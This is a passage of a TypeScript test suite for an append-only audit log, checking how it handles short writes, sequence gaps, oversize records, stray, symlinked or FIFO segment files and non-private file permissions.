        action: () => log.append({ event: registered({ n: 0 }) }),
      }),
    ).toBe<AuditLogProblem>("failed");
    expect(seqsOf({ directory })).toEqual(before);
  });

  it("fails the log on a short write, leaving the torn line for the next open to recover", () => {
    const directory = temporaryDirectory();
    const log = openLog({ directory });
    log.append({ event: registered({ n: 1 }) });
    const write = fs.writeSync;
    vi.spyOn(fs, "writeSync").mockImplementationOnce(
      (descriptor: number, data: unknown) => {
        if (!ArrayBuffer.isView(data))
          throw new Error("The audit log writes buffers, not strings");
        return write(
          descriptor,
          Buffer.from(data.buffer, data.byteOffset, shortWriteBytes),
        );
      },
    );

    expect(
      auditProblemOf({
        action: () => log.append({ event: registered({ n: 2 }) }),
      }),
    ).toBe<AuditLogProblem>("short_write");
    expect(
      auditProblemOf({
        action: () => log.append({ event: registered({ n: 3 }) }),
      }),
    ).toBe<AuditLogProblem>("failed");

    log.close();
    const reopened = openLog({ directory });
    reopened.append({ event: registered({ n: 4 }) });
    const { problems } = readAuditLog({ directory });
    expect(problems.map((problem) => problem.kind)).toContain("seq_gap");
  });

  it("shows a refused oversize record as a gap in seq", () => {
    const directory = temporaryDirectory();
    const log = openLog({ directory });
    log.append({ event: registered({ n: 1 }) });
    const oversized = storeFailed({
      message: "y".repeat(maxAuditStringLength),
    });
    auditProblemOf({ action: () => log.append({ event: oversized }) });
    log.append({ event: registered({ n: 2 }) });

    expect(readAuditLog({ directory }).problems).toEqual([
      { kind: "seq_gap", afterSeq: 1, nextSeq: 3 },
    ]);
  });

  it("refuses an oversize record without rolling a segment", () => {
    const directory = temporaryDirectory();
    const log = openLog({ directory });
    log.append({ event: registered({ n: 1 }) });
    const before = segmentNames({ directory });
    const oversized = storeFailed({
      message: "y".repeat(maxAuditStringLength),
    });
    auditProblemOf({ action: () => log.append({ event: oversized }) });

    expect(segmentNames({ directory })).toEqual(before);
  });

  it("refuses a record that cannot fit a segment, and keeps working", () => {
    const directory = temporaryDirectory();
    const log = openLog({ directory });
    const oversized = storeFailed({
      message: "y".repeat(maxAuditStringLength),
    });
    expect(
      auditProblemOf({ action: () => log.append({ event: oversized }) }),
    ).toBe<AuditLogProblem>("record_too_large");
    log.append({ event: registered({ n: 1 }) });
    // The refused record consumed seq 1, so the next record is seq 2.
    expect(seqsOf({ directory })).toEqual([2]);
  });

  it("refuses to append after close", () => {
    const log = openLog({ directory: temporaryDirectory() });
    log.close();
    expect(
      auditProblemOf({
        action: () => log.append({ event: registered({ n: 1 }) }),
      }),
    ).toBe<AuditLogProblem>("closed");
  });

  it("refuses bounds that cannot hold a record", () => {
    const directory = temporaryDirectory();
    const epoch = newEpoch();
    expect(
      auditProblemOf({
        action: () =>
          openAuditLog({
            directory,
            epoch,
            segmentBytes: minAuditSegmentBytes - 1,
            segmentCount: 1,
          }),
      }),
    ).toBe<AuditLogProblem>("invalid_bounds");
    expect(
      auditProblemOf({
        action: () =>
          openAuditLog({ directory, epoch, segmentBytes, segmentCount: 0 }),
      }),
    ).toBe<AuditLogProblem>("invalid_bounds");
  });

  it("refuses a directory entry that is not an audit segment", () => {
    const directory = temporaryDirectory();
    fs.writeFileSync(path.join(directory, "notes.txt"), "stray");
    expect(
      auditProblemOf({
        action: () =>
          openAuditLog({
            directory,
            epoch: newEpoch(),
            segmentBytes,
            segmentCount: 1,
          }),
      }),
    ).toBe<AuditLogProblem>("unexpected_entry");
  });

  it("refuses a symlinked segment", () => {
    const directory = temporaryDirectory();
    const target = path.join(temporaryDirectory(), "elsewhere.jsonl");
    fs.writeFileSync(target, "", { mode: privateFileMode });
    fs.symlinkSync(target, path.join(directory, "audit-1.jsonl"));
    expect(
      auditProblemOf({ action: () => readAuditLog({ directory }) }),
    ).toBe<AuditLogProblem>("not_regular_file");
  });

  // The listing's lstat refuses the FIFO before any open, so this does not
  // exercise O_NONBLOCK in readSegment. The swap race between the listing and
  // the open is untested.
  it("refuses a FIFO segment at the listing, without waiting for a writer", () => {
    const directory = temporaryDirectory();
    const filePath = path.join(directory, "audit-1.jsonl");
    plantFifo({ filePath });

    const opened = refusedBeforeWriter({
      filePath,
      run: () =>
        auditProblemOf({
          action: () =>
            openAuditLog({
              directory,
              epoch: newEpoch(),
              segmentBytes,
              segmentCount: manySegments,
            }),
        }),
    });
    const read = refusedBeforeWriter({
      filePath,
      run: () => auditProblemOf({ action: () => readAuditLog({ directory }) }),
    });

    expect([opened.beforeWriter, read.beforeWriter]).toEqual([true, true]);
    expect([opened.result, read.result]).toEqual<AuditLogProblem[]>([
      "not_regular_file",
      "not_regular_file",
    ]);
  });

  it("refuses a segment that is not private", () => {
    const directory = temporaryDirectory();
    const log = openLog({ directory });
    log.append({ event: registered({ n: 1 }) });
    log.close();
    fs.chmodSync(path.join(directory, "audit-1.jsonl"), groupReadableMode);
    expect(
      auditProblemOf({ action: () => readAuditLog({ directory }) }),
    ).toBe<AuditLogProblem>("wrong_mode");
  });
});
